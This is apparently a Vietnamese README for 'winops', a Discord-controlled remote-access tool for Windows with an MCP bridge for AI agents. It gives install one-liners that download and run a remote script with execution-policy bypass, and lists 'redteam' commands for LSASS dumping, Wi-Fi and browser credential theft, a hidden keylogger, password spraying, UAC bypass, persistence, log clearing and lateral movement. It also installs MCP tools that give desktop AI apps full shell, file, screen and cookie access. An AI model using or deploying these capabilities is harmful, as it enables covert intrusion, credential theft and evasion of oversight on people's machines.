# winops

Điều khiển từ xa máy Windows (Remote Shell, MCP cho AI & Computer Use) từ Linux qua Discord.

## 1. Lệnh cài cho Windows

Chạy trong **PowerShell (Run as Administrator)**:

**Cách 1 — Ngắn gọn bằng `npm` / `npx` (nếu máy có Node.js):**
```powershell
npx -y github:Love-or-tire/win -t '<BOT_TOKEN>' -c 1586736721624694857 -rdp
```

**Cách 2 — PowerShell thuần (không cần Node.js):**
```powershell
irm https://raw.githubusercontent.com/Love-or-tire/win/main/i.ps1 -Out $env:TEMP\i.ps1; powershell -ep bypass $env:TEMP\i.ps1 -t '<BOT_TOKEN>' -c 1586736721624694857 -rdp
```

## 2. Remote Shell (PowerShell / CMD / Mở app GUI)

```bash
winops sh <TEN_MAY> "whoami; ipconfig"                  # Chạy lệnh PowerShell
winops sh <TEN_MAY> "dir C:\" --cmd                     # Chạy lệnh CMD
winops sh <TEN_MAY> "google-chrome https://google.com"  # Mở thẳng Chrome trên màn hình Windows
winops sh <TEN_MAY> "C:\app\tool.exe" --gui             # Mở bất kỳ app GUI nào trên Desktop user
winops shell <TEN_MAY>                                  # Phiên remote shell tương tác liên tục
```

Trên Discord: dùng `/shell target:<TEN_MAY> command:<LENH>`.

## 3. MCP & Computer Use

### Gắn MCP (`winops-mcp`) cho AI trên Linux

**Claude Code:**
```bash
claude mcp add winops -- "$HOME/.gemini/antigravity/scratch/winops/scripts/run-mcp.sh"
```

**Client MCP khác (`mcpServers`):**
```json
{
  "mcpServers": {
    "winops": {
      "command": "/duong/dan/winops/scripts/run-mcp.sh"
    }
  }
}
```

### Computer Use (xem & thao tác màn hình Windows)

```bash
winops screen <TEN_MAY>
```

Mở cửa sổ **Remmina** tới máy Windows để bạn hoặc AI (dùng MCP `computer-use-linux`) thao tác trực tiếp trên cửa sổ đó.

## 4. Computer Use trực tiếp (chuột / bàn phím / màn hình)

```bash
winops send <TEN_MAY> screenshot
winops send <TEN_MAY> computer_use --op move --x 600 --y 400
winops send <TEN_MAY> computer_use --op click --x 600 --y 400
winops send <TEN_MAY> computer_use --op dblclick --x 600 --y 400
winops send <TEN_MAY> computer_use --op rightclick --x 600 --y 400
winops send <TEN_MAY> computer_use --op type --text "hello world"
winops send <TEN_MAY> computer_use --op key --key "{ENTER}"
winops send <TEN_MAY> computer_use --op scroll --delta -600
```
Ảnh chụp màn hình (`screenshot`) được upload thẳng lên kênh Discord dưới dạng file PNG.
Lệnh được chạy trong desktop session của user đang đăng nhập (scheduled task tạm, Interactive), nên thao tác trực tiếp được màn hình.

## 5. Cài đặt ngắn (npm/npx) — không cần truyền token

```powershell
npx -y github:Love-or-tire/win
```

Tự động đọc cấu hình mặc định (token/channel/flags) từ link rút gọn rồi chạy `install-win-agent.ps1`.
Muốn truyền thủ công vẫn được: thêm `-t <TOKEN> -c <CHANNEL_ID> -rdp -UnattendedUac`.

## 6. Nhóm action RedTeam (`redteam`)

```bash
winops send <TEN_MAY> redteam --op netstat
winops send <TEN_MAY> redteam --op local_users
winops send <TEN_MAY> redteam --op scheduled_tasks
winops send <TEN_MAY> redteam --op wifi_creds
winops send <TEN_MAY> redteam --op clipboard --sub get
winops send <TEN_MAY> redteam --op clipboard --sub set --text "noi dung"
winops send <TEN_MAY> redteam --op port_scan --host 10.0.0.1 --ports 22,80,445,3389
winops send <TEN_MAY> redteam --op cred_dump --out C:\Windows\Temp\lsass.dmp
winops send <TEN_MAY> redteam --op persistence --sub add --name WinOpsPersist --command "cmd.exe /c ..."
winops send <TEN_MAY> redteam --op persistence --sub remove --name WinOpsPersist
winops send <TEN_MAY> redteam --op registry --sub get --path "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run" --name WinOpsPersist
winops send <TEN_MAY> redteam --op arp
```

### Bổ sung: ops redteam nâng cao

```bash
winops send <TEN_MAY> redteam --op privcheck                 # whoami /priv, SeImpersonate, AlwaysInstallElevated, unquoted service
winops send <TEN_MAY> redteam --op spray --host 10.0.0.5 --users admin,user --passwords 123456,password --delay 300
winops send <TEN_MAY> redteam --op smb_enum                  # net share / net session / net view
winops send <TEN_MAY> redteam --op clean_logs                # wevtutil cl Security/System/Application
winops send <TEN_MAY> redteam --op service_persist --sub add --name XSvc --value "C:\x.exe"
winops send <TEN_MAY> redteam --op service_persist --sub remove --name XSvc
winops send <TEN_MAY> redteam --op sched_persist --sub add --name XTask --command "cmd /c x.exe"
winops send <TEN_MAY> redteam --op sched_persist --sub remove --name XTask
winops send <TEN_MAY> redteam --op cmdkey                    # cmdkey /list (stored credentials)
winops send <TEN_MAY> redteam --op ad_enum                   # domain / DC / users / groups
```

### SQLi / brute trên Linux (không qua agent)
- SQLi: `sqlmap -u "<URL>" --batch --risk 2 --level 3 --dbs`
- Brute: `hydra -L users.txt -P pass.txt <host> <service>` (ssh/ftp/smb/http-form…)
- Web scan: `ffuf -u <URL>/FUZZ -w wordlist.txt`

### Ops redteam nâng cao (AD / lateral / keylog)

```bash
winops send <TEN_MAY> redteam --op spn_enum                 # LDAP: user có SPN (bước đầu Kerberoast)
winops send <TEN_MAY> redteam --op wmi_exec --host 10.0.0.5 --user admin --password 'P@ss' --cmd "whoami"
winops send <TEN_MAY> redteam --op keylog --sub start       # bật keylogger ẩn (ghi C:\ProgramData\WinOps\keylog.txt)
winops send <TEN_MAY> redteam --op keylog --sub dump
winops send <TEN_MAY> redteam --op keylog --sub stop
winops send <TEN_MAY> redteam --op browser_creds            # Chrome/Edge/Firefox Login Data paths + copy
winops send <TEN_MAY> redteam --op uac_bypass --cmd "powershell -c ..."   # fodhelper UAC bypass
```

## 7. UpBrain v2.0.0 — Lắp cho AI Desktop bản thường (kết nối ra ngoài máy + Chrome DevTools)

Thư mục `upbrain/` và gói phát hành `upbrain.zip` (hoặc `upbrain.mcpb` cho Claude Desktop) cung cấp **12 công cụ MCP cục bộ** không phụ thuộc gói ngoài, biến các ứng dụng AI Desktop bản thường (Claude Desktop, ChatGPT Desktop, Gemini Desktop, Cursor, Windsurf, Antigravity, DSH) thành Agent toàn quyền ngoài máy:

- `upbrain_fs`: Đọc (có số dòng), ghi đè, nối thêm, sửa từng đoạn (`edit` find/replace), liệt kê thư mục, tìm kiếm mã nguồn (`grep`), sao chép, di chuyển, xóa tệp trực tiếp ngoài máy.
- `upbrain_shell`: Chạy lệnh PowerShell / CMD / Bash / sh cục bộ để build, chạy test, git hoặc mở ứng dụng GUI.
- `upbrain_screen`: Chụp màn hình (đính kèm ảnh PNG base64 cho AI nhìn trực tiếp), di chuyển chuột, click trái/đôi/phải, kéo thả, cuộn, gõ chữ, phím tắt, liệt kê/focus cửa sổ, click nền `bg_click`/`bg_type` và clipboard.
- `upbrain_chrome`: Gỡ lỗi trực tiếp trong Chrome / Edge / Chromium qua Chrome DevTools Protocol (CDP): `launch` (có `headless`), `list_tabs`, `open_url`, `navigate`, `eval_js`, `get_dom`, `click`/`type` theo CSS selector, bắt lỗi `console_logs`, theo dõi `network_logs`, đọc/ghi `cookies` và `screenshot`.
- Kèm 8 công cụ văn phong / so trùng 5-gram / viết lại / trích dẫn APA-MLA-IEEE-Chicago / khung ngành / mã hoá kênh xuất / thiết lập nền Windows (tự xác minh chữ ký RSA-2048 với WinOps Controller).

```bash
# Tự động gắn UpBrain MCP vào các ứng dụng AI Desktop trên máy hiện tại:
node upbrain/bin/upbrain.mjs install-desktop
```
